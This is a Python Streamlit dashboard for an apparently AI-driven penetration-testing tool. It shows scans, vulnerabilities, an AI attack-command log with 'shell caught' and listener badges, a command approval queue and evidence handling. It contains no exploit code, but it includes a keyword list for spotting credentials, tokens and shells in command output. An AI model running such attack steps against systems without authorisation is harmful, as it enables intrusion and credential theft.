    objective = session_details.get("objective", "")
    progress  = session_details.get("objective_progress", 0.0)
    prog_note = session_details.get("objective_progress_note", "")
    complete  = session_details.get("objective_complete", False)
    plan      = session_details.get("strategic_plan", [])
    refs      = session_details.get("reflections", [])

    if objective or plan or refs:
        st.markdown("---")
        st.markdown("### 🧠 Strategic Layer (AI Planner)")

        # Objective + progress bar
        if objective:
            if complete:
                st.success(f"✅ **OBJECTIVE COMPLETE** — {objective}")
            else:
                st.info(f"🎯 **Objective:** {objective}")
            pct = int(progress * 100)
            st.progress(progress, text=f"Progress: {pct}% — {prog_note or 'n/a'}")

        # Strategic plan steps
        if plan:
            st.markdown("**Current Plan:**")
            for i, step in enumerate(plan, 1):
                step_status = step.get("status", "pending")
                icon = "✅" if step_status == "done" else "🔄" if step_status == "in_progress" else "⏳"
                rationale = step.get("rationale", "")
                st.markdown(
                    f"{icon} **{i}.** {step.get('step', '')}  \n"
                    + (f"  ↳ *{rationale}*" if rationale else ""),
                    unsafe_allow_html=False,
                )

        # Latest reflection
        if refs:
            with st.expander("💬 Latest Strategist Reflection"):
                # Show last 3 reflections newest-first
                for r in reversed(refs[-3:]):
                    st.markdown(f"- {r}")


def show_scan_results(session_details: Dict):
    """Show scan results."""
    discovered_hosts = session_details.get("discovered_hosts", [])

    if not discovered_hosts:
        st.info("No discovered hosts are available for this session yet.")
        return

    for host in discovered_hosts:
        host_label = host.get("host") or host.get("ip") or "Unknown Host"
        ports = host.get("ports", [])

        with st.expander(f"🔍 {host_label} ({len(ports)} open ports)"):
            st.markdown(f"**IP:** `{host.get('ip', 'Unknown')}`")
            if host.get("hostname"):
                st.markdown(f"**Hostname:** `{host['hostname']}`")
            st.markdown(f"**Status:** {host.get('status', 'unknown').upper()}")
            if host.get("os_guess"):
                st.markdown(f"**OS Guess:** {host['os_guess']}")
            if host.get("os_family"):
                st.markdown(
                    f"**OS Classification:** `{host['os_family']}` "
                    f"(confidence {float(host.get('os_confidence') or 0):.2f})"
                )
                if host.get("architecture"):
                    st.markdown(
                        f"**Architecture:** `{host['architecture']}` "
                        f"(confidence {float(host.get('architecture_confidence') or 0):.2f})"
                    )
                if host.get("os_evidence"):
                    st.caption("Evidence: " + "; ".join(host["os_evidence"][:4]))

            if not ports:
                st.caption("No open ports recorded for this host.")
                continue

            for port in ports:
                port_number = port.get("port", 0)
                risk = "high" if port_number in [445, 139] else "medium" if port_number == 22 else "low"
                risk_class = f"{risk}-risk"

                st.markdown(f"""
                <div class='command-card {risk_class}'>
                    <strong>Port {port_number}/{port.get('protocol', 'tcp')}</strong><br>
                    Service: {port.get('service', 'unknown')}<br>
                    Version: {port.get('version') or 'Unknown'}<br>
                    State: {port.get('state', 'unknown')}<br>
                    Risk: <strong>{risk.upper()}</strong>
                </div>
                """, unsafe_allow_html=True)


def show_vulnerabilities(session_details: Dict):
    """Show structured vulnerability findings (Nmap NSE vuln scripts + optional
    Vulners CVE enrichment - see core/orchestrator.py _run_vulnerability_analysis)."""
    vulnerabilities = session_details.get("vulnerabilities", [])

    if not vulnerabilities:
        session_status = session_details.get("status", "")
        if session_status in ("scanning", "analyzing", "executing"):
            st.info("⏳ Vulnerability scan in progress — findings will appear here automatically.")
        else:
            st.info(
                "No vulnerability findings recorded for this target. "
                "The pipeline scans each open port with **Nmap NSE vuln scripts**, "
                "queries **NIST NVD** (free, no key) per discovered service, "
                "and searches **local ExploitDB** via searchsploit — all automatically. "
                "An empty result means those sources found no matching CVEs for the "
                "detected service versions, which is normal for patched or non-standard targets. "
                "Use the **Threat Intel** tab for manual open-web research on specific services."
            )
        return

    high = [v for v in vulnerabilities if v.get("risk_level") == "high"]
    medium = [v for v in vulnerabilities if v.get("risk_level") == "medium"]
    low = [v for v in vulnerabilities if v.get("risk_level") == "low"]

    col1, col2, col3, col4 = st.columns(4)
    with col1:
        st.metric("Total Findings", len(vulnerabilities))
    with col2:
        st.metric("High Risk", len(high))
    with col3:
        st.metric("Medium Risk", len(medium))
    with col4:
        st.metric("Low Risk", len(low))

    st.markdown("---")

    # Highest risk first
    risk_order = {"high": 0, "medium": 1, "low": 2, "unknown": 3}
    sorted_vulns = sorted(vulnerabilities, key=lambda v: risk_order.get(v.get("risk_level"), 3))

    for v in sorted_vulns:
        risk = v.get("risk_level", "unknown")
        risk_class = f"{risk}-risk" if risk in ("high", "medium", "low") else ""
        cve_ids = v.get("cve_ids") or []
        cve_label = ", ".join(cve_ids) if cve_ids else "No CVE assigned"
        location = f"{v.get('host', '?')}:{v.get('port')}" if v.get("port") else v.get("host", "?")

        with st.expander(f"{'🔴' if risk=='high' else '🟠' if risk=='medium' else '🟢'} {v.get('name', 'Unnamed finding')} — {cve_label}"):
            st.markdown(f"""
            <div class='command-card {risk_class}'>
                <strong>Location:</strong> {location} ({v.get('service') or 'unknown service'} {v.get('service_version') or ''})<br>
                <strong>Risk:</strong> {risk.upper()}{f" (CVSS {v['cvss_score']})" if v.get('cvss_score') is not None else ""}<br>
                <strong>CVE(s):</strong> {cve_label}<br>
                <strong>Source:</strong> {v.get('source_tool', 'unknown')}<br>
                <strong>Status:</strong> {v.get('status', 'confirmed')}<br>
                <strong>Discovered:</strong> {v.get('discovered_at', 'Unknown')}
            </div>
            """, unsafe_allow_html=True)

            if v.get("description"):
                st.markdown("**Description:**")
                st.write(v["description"])

            refs = v.get("reference_urls") or []
            if refs:
                st.markdown("**References:**")
                for url in refs:
                    st.markdown(f"- {url}")


def show_ai_decisions(session_details: Dict):
    """Show AI command log — compact list with notable findings surfaced."""
    ai_decisions = session_details.get("ai_decisions", [])
    commands_executed = session_details.get("commands_executed", [])

    if not ai_decisions:
        st.info("AI decisions will appear here as the AI analyzes scan results.")
        return

    # Build lookup: command string -> execution record
    cmd_lookup: Dict = {}
    for rec in commands_executed:
        key = (rec.get("command") or "").strip()
        if key:
            cmd_lookup[key] = rec

    _notable_kw = [
        "password", "credential", "hash", "token", "secret", "api_key",
        "vulnerability", "cve-", "found", "admin", "root", "shell",
        "exploit", "login successful", "authentication success",
    ]

    risk_icon = {"low": "🟢", "medium": "🟡", "high": "🔴"}

    # --- Notable findings (top) -------------------------------------------
    notable = []
    for dec in ai_decisions:
        cmd = (dec.get("suggested_command") or "").strip()
        rec = cmd_lookup.get(cmd)
        if rec and rec.get("success"):
            out = ((rec.get("output") or "") + (rec.get("error") or "")).lower()
            if any(kw in out for kw in _notable_kw):
                notable.append((dec, rec))

    if notable:
        st.markdown("### 🔍 Notable Findings")
        for dec, rec in notable:
            cmd = dec.get("suggested_command", "")
            out = (rec.get("output") or "").strip()
            phase = dec.get("attack_phase", dec.get("context", ""))
            st.markdown(f"**`{cmd}`** — _{phase}_")
            st.code(out[:2000] + ("…" if len(out) > 2000 else ""), language="text")
        st.markdown("---")

    # --- Compact command log ------------------------------------------------
    st.markdown(f"### 🤖 AI Command Log &nbsp; `{len(ai_decisions)} decisions`")

    for index, decision in enumerate(reversed(ai_decisions), start=1):
        cmd = (decision.get("suggested_command") or "no command").strip()
        risk = str(decision.get("risk_level", "unknown")).lower()
        phase = decision.get("attack_phase", decision.get("context", "—"))
        ts = (decision.get("timestamp") or "")[:16].replace("T", " ")
        icon = risk_icon.get(risk, "⚪")

        rec = cmd_lookup.get(cmd)
        if rec is None:
            status_icon = "⏳"
        elif rec.get("success"):
            status_icon = "✅"
        else:
            status_icon = "❌"

        _ctx = decision.get("context", "")
        _ctx_badge = ""
        if _ctx == "loop_prevention":
            _ctx_badge = " 🔁 loop"
        elif _ctx == "auto_pivot":
            _ctx_badge = " 🔄 pivot"
        elif _ctx == "pivot_limit_reached":
            _ctx_badge = " 🛑 pivot-limit"
        elif _ctx == "no_next_step":
            _ctx_badge = " 🤔 no-step"
        elif _ctx == "loop_error":
            _ctx_badge = " ⚠️ error"
        elif _ctx == "watchdog_stalled":
            _ctx_badge = " 🐕 watchdog"
        elif _ctx == "handler_started":
            _ctx_badge = " 🎧 listener"
        elif _ctx == "shell_caught":
            _ctx_badge = " 🐚 shell!"
        elif _ctx == "operator_instruction":
            _ctx_badge = " 🧭 steer"
        elif _ctx == "self_critique_reject":
            _ctx_badge = " 🛡 vetoed"

        label = (
            f"{status_icon} {icon} `{cmd[:90]}{'…' if len(cmd) > 90 else ''}`"
            f" — {phase}{_ctx_badge} &nbsp; `{ts}`"
        )
        with st.expander(label, expanded=False):
            st.caption(f"Risk: **{risk.upper()}**  ·  Phase: **{phase}**  ·  {ts}")
            if rec is not None:
                out = (rec.get("output") or "").strip()
                if out:
                    st.code(out[:3000] + ("…" if len(out) > 3000 else ""), language="text")
                elif rec.get("error"):
                    st.code((rec.get("error") or "")[:1000], language="text")
                else:
                    st.caption("_No output captured._")
            else:
                st.caption("_Pending execution._")
            with st.expander("🧠 AI Reasoning", expanded=False):
                st.text(decision.get("reasoning") or "No reasoning recorded.")


def show_commands(session_details: Dict):
    """Show command execution history and pending commands."""
    st.markdown("### ⏳ Pending Commands")

    pending_commands = get_pending_commands(session_details["session_id"])

    for cmd in pending_commands:
        risk = cmd.get("risk_level")
        if not risk:
            risk = "high" if cmd.get("requires_approval") else "low"
        risk_class = f"{risk}-risk"

        col1, col2 = st.columns([3, 1])

        with col1:
            st.markdown(f"""
            <div class='command-card {risk_class}'>
                <strong>Command ID:</strong> <code>{cmd['command_id']}</code><br>
                <strong>Command:</strong> <code>{cmd['command']}</code><br>
                <strong>Risk:</strong> {risk.upper()}<br>
                <strong>Queued:</strong> {cmd.get('timestamp', 'Unknown')}
            </div>
            """, unsafe_allow_html=True)

        with col2:
            approve_col, deny_col = st.columns(2)
            with approve_col:
                if st.button("✅", key=f"approve_{cmd['command_id']}", help="Approve command", disabled=not can_review()):
                    result = approve_command(session_details["session_id"], cmd["command_id"])
                    if result:
                        st.success(f"Command {cmd['command_id']} approved.")
                        st.rerun()
                    else:
                        st.error("Failed to approve command.")
            with deny_col:
                if st.button("❌", key=f"deny_{cmd['command_id']}", help="Deny command", disabled=not can_review()):
                    result = deny_command(session_details["session_id"], cmd["command_id"])
                    if result:
                        st.warning(f"Command {cmd['command_id']} denied.")
                        st.rerun()
                    else:
                        st.error("Failed to deny command.")

    if not pending_commands:
        st.info("No pending commands requiring approval.")

    st.markdown("---")
    st.markdown("### 📜 Command History")

    command_history = session_details.get("commands_executed", [])

    # ── Search / filter bar ────────────────────────────────────────────────
    sf1, sf2 = st.columns([3, 1])
    with sf1:
        search_kw = st.text_input(
            "🔍 Search commands & output",
            placeholder="e.g. 80/tcp, login, hydra …",
            key=f"cmd_search_{session_details.get('session_id', '')}",
            label_visibility="collapsed",
        )
    with sf2:
        filter_status = st.selectbox(
            "Status",
            ["All", "Success", "Failed"],
            key=f"cmd_filter_{session_details.get('session_id', '')}",
            label_visibility="collapsed",
        )

    # Apply filters
    filtered = command_history
    if filter_status == "Success":
        filtered = [c for c in filtered if c.get("success")]
    elif filter_status == "Failed":
        filtered = [c for c in filtered if not c.get("success")]
    if search_kw:
        kw_lower = search_kw.lower()
        filtered = [
            c for c in filtered
            if kw_lower in (c.get("command") or "").lower()
            or kw_lower in (c.get("output") or "").lower()
            or kw_lower in (c.get("error") or "").lower()
        ]

    st.caption(f"Showing {len(filtered)} / {len(command_history)} commands")

    for cmd in filtered:
        success = cmd.get("success", False)
        status_icon = "✅" if success else "❌"
        status_label = "success" if success else "failed"
        command_preview = cmd.get("command", "Unknown command")

        with st.expander(f"{status_icon} {command_preview[:80]}"):
            st.markdown(f"**Command:** `{command_preview}`")
            st.markdown(f"**Status:** {status_label}")
            st.markdown(f"**Timestamp:** {cmd.get('timestamp', 'Unknown')}")
            st.markdown(f"**Return Code:** {cmd.get('return_code', 'N/A')}")
            st.markdown("**Output:**")
            output_text = cmd.get("output") or "No stdout captured."
            # Highlight search keyword in displayed output
            if search_kw and search_kw.lower() in output_text.lower():
                # Show a snippet around the first match for large outputs
                idx = output_text.lower().find(search_kw.lower())
                start = max(0, idx - 200)
                end = min(len(output_text), idx + 500)
                snippet = output_text[start:end]
                if start > 0:
                    snippet = "…" + snippet
                if end < len(output_text):
                    snippet = snippet + "…"
                st.code(snippet, language="text")
                if len(output_text) > 700:
                    with st.expander("Show full output"):
                        st.code(output_text, language="text")
            else:
                st.code(output_text, language="text")
            if cmd.get("error"):
                st.markdown("**Error:**")
                st.code(cmd["error"], language="text")

    if not filtered:
        if search_kw or filter_status != "All":
            st.info("No commands match the current filter.")
        else:
            st.info("No commands have been executed for this session yet.")

    st.markdown("---")
    st.markdown("### 💻 Manual Command Execution")
    
    # Manual command execution
    manual_command = st.text_area(
        "Enter command to execute:",
        placeholder="nmap -sV 192.168.1.1",
        height=100
    )
    
    col1, col2, col3 = st.columns([1, 1, 2])
    
    with col1:
        auto_approve = st.checkbox("Auto-approve", value=False)

    with col2:
        if st.button("▶️ Execute", use_container_width=True, disabled=not (can_operate() and can_read_sensitive())) and manual_command:
            result = execute_command(session_details["session_id"], manual_command, auto_approve)
            if not result:
                st.error("Failed to submit command.")
            elif result.get("status") == "pending_approval":
                st.info(f"Command submitted for approval. ID: {result.get('command_id')}")
            else:
                st.success("Command executed successfully.")
            st.rerun()

    with col3:
        st.caption("Uncheck Auto-approve to queue for manual review before execution.")


def show_evidence(session_details: Dict):
    """Manifest-only preview; raw bytes are fetched only after a separate click."""
    sid = session_details["session_id"]
    path = session_path(sid)
    result = dashboard_api("GET", path + "/artifacts")
    if result.get("error"):
        st.warning("Artifact manifests unavailable. No raw evidence was requested.")
    manifests = result.get("artifacts", [])
    fields = ("id", "attempt_id", "stream", "outcome", "sha256", "sha256_scope",
              "size_bytes", "stored_bytes", "truncated", "encrypted", "protection")
    st.caption("Safe preview shows manifest metadata only, not evidence bodies or command output.")
    if manifests:
        st.dataframe([{k: m[k] for k in fields if k in m} for m in manifests], hide_index=True)
        if any(m.get("truncated") for m in manifests):
            st.warning("Evidence is partial: at least one artifact was truncated.")
        ids = [m["id"] for m in manifests]
        artifact_id = st.selectbox("Artifact to download", ids, key=f"artifact_select_{sid}")
        ack = st.checkbox("I acknowledge raw evidence may contain credentials and sensitive data",
                          value=False, key=f"raw_ack_{sid}")
        raw_key = f"raw_artifact_{sid}"
        cached = st.session_state.get(raw_key, {})
        if not ack or cached.get("id") != artifact_id or not can_read_sensitive():
            st.session_state.pop(raw_key, None)
        if st.button("Prepare Sensitive Evidence Download", key=f"raw_prepare_{sid}",
                     disabled=not (ack and can_read_sensitive())) and ack and can_read_sensitive():
            st.session_state.pop(raw_key, None)
            raw = dashboard_api("GET", path + f"/artifacts/{quote(artifact_id, safe='')}/content",
                                params={"acknowledge_sensitive": "true"}, raw=True)
            if raw.get("error"):
                st.error(raw["error"])
            else:
                st.session_state[raw_key] = {"id": artifact_id, "content": raw["content"]}
        if ack and can_read_sensitive() and raw_key in st.session_state:
            st.download_button("Download Sensitive Evidence", st.session_state[raw_key]["content"],
                               file_name="sensitive-evidence.bin", mime="application/octet-stream",
                               key=f"raw_download_{sid}")
    else:
        st.session_state.pop(f"raw_artifact_{sid}", None)
        st.info("No committed evidence manifests available.")
    show_legacy_evidence_exports(session_details)


def submit_finding_review(session_id, finding_id, manifests, kind, result, method, refs, acknowledged,
                          command_id="", attempt_id=""):
    """Only actionable server UUIDs and this session's committed artifacts."""
    if (not re.fullmatch(r"[0-9a-f]{8}-[0-9a-f]{4}-[1-8][0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}", finding_id)
            or acknowledged is not True or not method.strip() or len(method) > 200
            or any(ord(c) < 32 or ord(c) == 127 for c in method)
            or not 1 <= len(refs) <= 32 or len(refs) != len(set(refs))
            or not set(refs).issubset({m.get("id") for m in manifests})
            or kind not in {"verification", "remediation", "retest"}
            or result not in ({"applied"} if kind == "remediation" else {"positive", "negative", "inconclusive"})):
        return {"error": "Review requires an actionable finding UUID, a method, committed artifacts, and explicit acknowledgement."}
    command_id, attempt_id = command_id.strip(), attempt_id.strip()
    if bool(command_id) != bool(attempt_id) or (command_id and any(
            not re.fullmatch(r"[A-Za-z0-9][A-Za-z0-9_.-]{0,199}", value) for value in (command_id, attempt_id))):
        return {"error": "Runtime evidence binding requires both command ID and attempt ID (at most 200 characters each)."}
    payload = {
        "kind": kind, "result": result, "method": method.strip(),
        "artifact_refs": refs, "acknowledge_review": True,
    }
    if command_id:
        payload.update(command_id=command_id, attempt_id=attempt_id)
    return dashboard_api("POST", session_path(session_id) + f"/vulnerabilities/{finding_id}/verification", payload)


def show_finding_lifecycle(session_id, snapshot):
    st.caption("Server-sanitized findings. Source labels, severity and successful commands are not verification.")
    if snapshot.get("error"):
        st.warning("Safe findings unavailable.")
        return
    findings = snapshot.get("findings", [])
    if not findings:
        st.info("No findings in this snapshot. This does not establish complete coverage.")
        return
    fields = ("id", "name", "severity", "verification", "lifecycle", "remediation_verified", "source_status", "host", "port", "service", "evidence_refs", "provenance")
    st.dataframe([{k: f[k] for k in fields if k in f} for f in findings], hide_index=True)
    if not can_review() or not can_read_sensitive():
        st.caption("Lifecycle review requires a reviewer role and access to committed artifact metadata. Operators cannot approve their own execution through this form.")
        return
    actionable = [f["id"] for f in findings if re.fullmatch(
        r"[0-9a-f]{8}-[0-9a-f]{4}-[1-8][0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}", f.get("id", ""))]
    if not actionable:
        st.warning("Legacy findings have no actionable UUID. Review is unavailable until IDs are persisted by the server.")
        return
    manifests = dashboard_api("GET", session_path(session_id) + "/artifacts").get("artifacts", [])
    finding_id = st.selectbox("Finding UUID", actionable, key=f"review_finding_{session_id}")
    # Outside the form so result choices update immediately when the lifecycle kind changes.
    kind = st.selectbox("Lifecycle action", ["verification", "remediation", "retest"], key=f"review_kind_{session_id}")
    with st.form(f"finding_review_{session_id}_{finding_id}_{kind}"):
        result = st.selectbox("Review result", ["applied"] if kind == "remediation" else ["inconclusive", "positive", "negative"])
        method = st.text_input("Actual review method (required)", max_chars=200)
        refs = st.multiselect("Committed artifact references (required)", [m["id"] for m in manifests])
        st.caption("Without both runtime IDs this is review-only, not runtime-bound verification. The server validates command, attempt, target, and artifacts when both are supplied.")
        command_id = st.text_input("Runtime command ID (optional pair)", max_chars=200)
        attempt_id = st.text_input("Runtime attempt ID (optional pair)", max_chars=200)
        acknowledged = st.checkbox("I reviewed these actual artifacts and acknowledge this operator assessment", value=False)
        submitted = st.form_submit_button("Record Lifecycle Review", disabled=not can_review() or not manifests)
        if submitted and can_review():
            response = submit_finding_review(session_id, finding_id, manifests, kind, result, method, refs, acknowledged,
                                             command_id, attempt_id)
            if response.get("error"):
                st.error(response["error"])
            else:
                st.session_state.pop(f"safe_snapshot_{session_id}", None)
                st.success("Review recorded. Refresh to see the server's updated verification state.")


def show_assessment(session_id):
    path = session_path(session_id) + "/assessment"
    st.caption("Declared endpoint x role x category coverage. Import does not execute requests or establish verification. Use credential references only, never credential literals.")
    with st.expander("Import OpenAPI JSON"):
        with st.form(f"assessment_import_{session_id}"):
            upload = st.file_uploader("OpenAPI 3.x JSON (maximum 2 MiB)", type=["json"], key=f"openapi_{session_id}")
            base_url = st.text_input("Explicit base URL (no credentials)")
            roles = st.text_area("Roles JSON (env:, vault:, or keyring: references only)", value='{"anonymous": null}')
            categories = st.text_input("Categories (comma separated)", value="observation")
            if st.form_submit_button("Import Declared Inventory", disabled=not (can_operate() and can_read_sensitive())) and can_operate() and can_read_sensitive():
                try:
                    document = read_local_json(upload)
                    role_map = json.loads(roles)
                    if not isinstance(document, dict) or not isinstance(role_map, dict):
                        raise ValueError
                    response = dashboard_api("POST", path + "/import", {
                        "document": document, "base_url": base_url, "roles": role_map,
                        "categories": [c.strip() for c in categories.split(",") if c.strip()],
                    })
                    if response.get("error"):
                        st.error(response["error"])
                    else:
                        st.success("Inventory imported without executing tests.")
                except (ValueError, TypeError, UnicodeError, RecursionError):
                    st.error("Select bounded OpenAPI JSON and a roles object. Input contents are not displayed.")
    assessment = dashboard_api("GET", path)
    if assessment.get("error"):
        st.info("Assessment inventory unavailable or not imported.")
        return
    snapshot = assessment.get("snapshot", {})
    endpoints = snapshot.get("endpoints", [])
    coverage = snapshot.get("coverage", [])
    # Do not render imported documents, role credential refs, or arbitrary metadata.
    st.dataframe([{k: e[k] for k in ("id", "method", "path") if k in e} for e in endpoints], hide_index=True)
    st.dataframe([{k: c[k] for k in ("endpoint_id", "role", "category", "status", "attempts", "evidence_ref") if k in c}
                  for c in coverage], hide_index=True)
    if not coverage:
        st.warning("Coverage matrix is empty/incomplete.")
        return
    if any(c.get("status") != "verified" for c in coverage):
        st.warning("Coverage is partial. Attempts, blocked and skipped cells are not verified tests.")
    with st.form(f"coverage_update_{session_id}"):
        index = st.selectbox("Coverage cell", list(range(len(coverage))), format_func=lambda i:
                             " / ".join(str(coverage[i].get(k, "")) for k in ("endpoint_id", "role", "category")))
        statuses = ["attempted", "inconclusive", "blocked", "skipped"]
        if can_review():
            statuses.append("verified")
        status = st.selectbox("New coverage status", statuses)
        evidence_ref = st.text_input("Evidence reference (evidence:..., required for verified)")
        allowed = ui_allows("PATCH", "/api" + path + "/coverage")
        if st.form_submit_button("Record Attempt / Status", disabled=not allowed) and allowed:
            if (status == "attempted" and evidence_ref.strip()) or (status == "verified" and not evidence_ref.strip()):
                st.error("Attempts cannot attach evidence; verified status requires an evidence reference.")
            else:
                payload = {k: coverage[index][k] for k in ("endpoint_id", "role", "category")}
                payload["status"] = status
                if evidence_ref.strip():
                    payload["evidence_ref"] = evidence_ref.strip()
                response = dashboard_api("PATCH", path + "/coverage", payload)
                if response.get("error"):
                    st.error(response["error"])
                else:
                    st.success("Coverage updated. Refresh to see the durable server state.")


def show_operations(session_id):
    path = session_path(session_id)
    for title, suffix, section, fields in (
        ("Model Usage Summary", "/telemetry/summary", "summary", ("events", "calls", "blocked", "errors", "pending", "unknown_usage_calls", "unknown_cost_calls", "total_tokens", "cost_usd", "budget_tokens", "budget_cost_usd")),
        ("Model Usage Events", "/telemetry/events", "events", ("id", "purpose", "operation_id", "retry_ordinal", "provider", "model", "status", "latency_ms", "input_tokens", "output_tokens", "total_tokens", "cost_usd", "estimated_input_tokens", "estimated_output_tokens", "estimated_cost_usd", "reserved_tokens", "reserved_cost_usd", "parse_result")),
        ("Session Preflight", "/preflight", "checks", ("name", "id", "status")),
        ("Operations / Checkpoints", "/operations", "operations", ("id", "operation_id", "attempt_id", "status", "state", "checkpoint", "config_revision", "created_at", "updated_at", "artifact_refs", "command_id")),
    ):
        st.markdown(f"#### {title}")
        if not ui_allows("GET", "/api" + path + suffix):
            st.caption("This identity cannot read these operational records.")
            continue
        result = dashboard_api("GET", path + suffix)
        if result.get("error"):
            st.info(f"{title} unavailable. No operational state inferred.")
            continue
        if section == "summary":
            summary = result.get("summary", {})
            st.write({k: summary[k] for k in fields if k in summary})
            st.caption("Actual usage and cost may be unknown. Estimates and budget reservations are separate, not actuals.")
            continue
        if section == "checks":
            render_checks(result)
            continue
        rows = result.get(section, [])
        if isinstance(rows, dict):
            rows = [rows]
        st.dataframe([{k: row[k] for k in fields if k in row} for row in rows if isinstance(row, dict)], hide_index=True)
        if section == "operations" and any(row.get("state") == "needs_reconciliation" for row in rows if isinstance(row, dict)):
            st.warning("Operations need reconciliation. Do not assume commands can be safely replayed.")
        if not rows:
            st.caption("No records supplied by the server.")


def read_local_json(upload):
    """Bounded local upload only; never accept a server path or fetch a URL."""
    if upload is None or upload.size > 2 * 1024 * 1024:
        raise ValueError("Expected a local JSON upload of at most 2 MiB.")
    data = upload.getvalue()
    if len(data) > 2 * 1024 * 1024:
        raise ValueError("JSON exceeds upload limit.")

    def unique_fields(pairs):
        result = {}
        for key, value in pairs:
            if key in result:
                raise ValueError("Duplicate JSON fields are not supported.")
            result[key] = value
        return result

    document = json.loads(data, object_pairs_hook=unique_fields)
    if not isinstance(document, dict):
        raise ValueError("Expected a JSON object.")
    json.dumps(document, allow_nan=False)
    return document


def import_source_upload(session_id, kind, upload, source_id="", revision="", digest=""):
    try:
        payload = {"kind": kind, "document": read_local_json(upload)}
        if kind == "sarif":
            payload.update(source_id=source_id.strip(), revision=revision.strip(), digest=digest.strip())
        elif kind != "manifest":
            raise ValueError
        if len(json.dumps(payload).encode("utf-8")) > 2 * 1024 * 1024:
            raise ValueError
    except (ValueError, TypeError, UnicodeError, RecursionError):
        return {"error": "Select a bounded, strict local JSON object. Source contents and server paths are not accepted."}
    return dashboard_api("POST", session_path(session_id) + "/sources/import", payload)


def show_sources_and_handoffs(session_id, snapshot):
    if not can_read_sensitive():
        st.info("Source metadata and handoffs require sensitive-read permission.")
        return
    path = session_path(session_id)
    st.caption("Source metadata is untrusted inventory, not runtime evidence or verified coverage. Upload local JSON only; no repository/server path is read.")
    kind = st.selectbox("Source import kind", ["manifest", "sarif"], key=f"source_kind_{session_id}")
    with st.form(f"source_import_{session_id}_{kind}"):
        upload = st.file_uploader("Source manifest / SARIF JSON (maximum 2 MiB)", type=["json"], key=f"source_upload_{session_id}_{kind}")
        source_id = revision = digest = ""
        if kind == "sarif":
            source_id = st.text_input("SARIF source ID", max_chars=80)
            revision = st.text_input("SARIF revision", max_chars=160)
            digest = st.text_input("SARIF SHA256 digest", max_chars=71)
        else:
            st.caption("Manifest v1 requires source_id, revision, digest, base_url, and operations with relative file/line locations. Do not include source contents.")
        if st.form_submit_button("Import Source Metadata", disabled=not can_operate()) and can_operate():
            result = import_source_upload(session_id, kind, upload, source_id, revision, digest)
            if result.get("error"):
                st.error(result["error"])
            else:
                st.success("Source metadata imported. No execution or verification was performed.")
    source_response = dashboard_api("GET", path + "/sources")
    sources = source_response.get("sources", [])
    if source_response.get("error"):
        st.warning("Source inventory unavailable.")
    st.dataframe([{k: source[k] for k in ("source_id", "kind", "revision", "digest", "trust", "coverage") if k in source}
                  for source in sources], hide_index=True)
    references = sorted({"source:" + source["source_id"] for source in sources} | {
        "finding:" + finding["id"] for finding in snapshot.get("findings", []) if re.fullmatch(
            r"[0-9a-f]{8}-[0-9a-f]{4}-[1-8][0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}", finding.get("id", ""))})
    st.markdown("#### Analysis-Only Handoff")
    st.warning("Specialists produce hypotheses, not findings or proof. A handoff uses the model budget but cannot execute commands or mark coverage verified.")
    result_key = f"handoff_result_{session_id}"
    with st.form(f"handoff_{session_id}"):
        role = st.selectbox("Specialist role", ["authorization", "api", "source", "evidence"])
        question = st.text_area("Specialist question (no credentials)", max_chars=4096)
        refs = st.multiselect("Session-owned context references (maximum 16)", references)
        if st.form_submit_button("Run Analysis-Only Handoff", disabled=not can_operate()) and can_operate():
            payload = {"role": role, "question": question.strip(), "references": [{"ref": ref, "summary": ""} for ref in refs]}
            st.session_state.pop(result_key, None)
            if not question.strip() or len(refs) > 16 or len(json.dumps(payload).encode("utf-8")) > 16384:
                st.error("A bounded question and at most 16 session-owned references are required.")
            else:
                response = dashboard_api("POST", path + "/handoffs", payload)
                if response.get("error"):
                    st.error(response["error"])
                else:
                    st.session_state[result_key] = response.get("result", {})
    if result_key in st.session_state:
        result = st.session_state[result_key]
        st.caption("Untrusted, server-redacted specialist analysis. Not runtime evidence; never treated as verification.")
        st.write({k: result[k] for k in ("handoff_id", "role", "status", "uncertainty", "hypotheses", "missing_evidence", "citations") if k in result})

    st.markdown("#### Bounded Multi-role Review")
    st.warning("Selected specialists analyze only the supplied session references. They cannot run tools, create findings, verify issues, or change coverage.")
    st.caption("Each selected role consumes one of the session's four persisted specialist handoffs.")
    batch_key = f"handoff_review_result_{session_id}"
    with st.form(f"handoff_review_{session_id}"):
        roles = st.multiselect(
            "Analysis roles", ["authorization", "api", "source", "evidence"],
            default=["api", "evidence"], max_selections=4,
        )
        review_question = st.text_area("Review question", max_chars=4096, key=f"review_question_{session_id}")
        review_refs = st.multiselect("Session references for review", references, key=f"review_refs_{session_id}")
        if st.form_submit_button("Run Bounded Multi-role Review", disabled=not can_operate()) and can_operate():
            payload = {"roles": roles, "question": review_question.strip(),
                       "references": [{"ref": ref, "summary": ""} for ref in review_refs]}
            st.session_state.pop(batch_key, None)
            if not 2 <= len(roles) <= 4 or not review_question.strip() or not review_refs:
                st.error("Choose two to four roles, a question, and at least one session reference.")
            else:
                response = dashboard_api("POST", path + "/handoffs/review", payload)
                if response.get("error"):
                    st.error(response["error"])
                else:
                    st.session_state[batch_key] = response.get("results", [])
    if batch_key in st.session_state:
        st.caption("These are independent, untrusted hypotheses. No result is a finding or verification.")
        for result in st.session_state[batch_key]:
            st.write({k: result[k] for k in ("role", "status", "uncertainty", "hypotheses", "missing_evidence", "citations") if k in result})

    handoffs = dashboard_api("GET", path + "/handoffs")
    if handoffs.get("error"):
        st.info("Handoff audit history unavailable.")
    else:
        st.dataframe([{k: record[k] for k in ("id", "role", "status", "citations", "uncertainty", "hypothesis_count", "missing_evidence_count") if k in record}
                      for record in handoffs.get("handoffs", [])], hide_index=True)


def show_legacy_evidence_exports(session_details: Dict):
    """Retained sensitive formats are opt-in, never the default sharing path."""
    if not sensitive_export_ack(session_details.get("session_id", ""), scope="evidence"):
        return
    st.markdown("---")
    st.markdown("### 📤 Evidence Export")

    sid = session_details.get("session_id", "")
    col1, col2, col3 = st.columns(3)

    # Export state keys — bytes/str stashed here on click so the download button
    # persists across the rerun a download click triggers (see the report-download
    # note in display_session_details).
    _json_key = f"_export_json_{sid}"
    _pdf_key = f"_export_pdf_{sid}"
    _html_key = f"_export_html_{sid}"

    # ── JSON export ────────────────────────────────────────────────────────
    with col1:
        if st.button("📄 Export as JSON", use_container_width=True):
            import json as _json
            payload = {
                "session_id": sid,
                "target_ip": session_details.get("target_ip"),
                "created_at": session_details.get("created_at"),
                "status": session_details.get("status"),
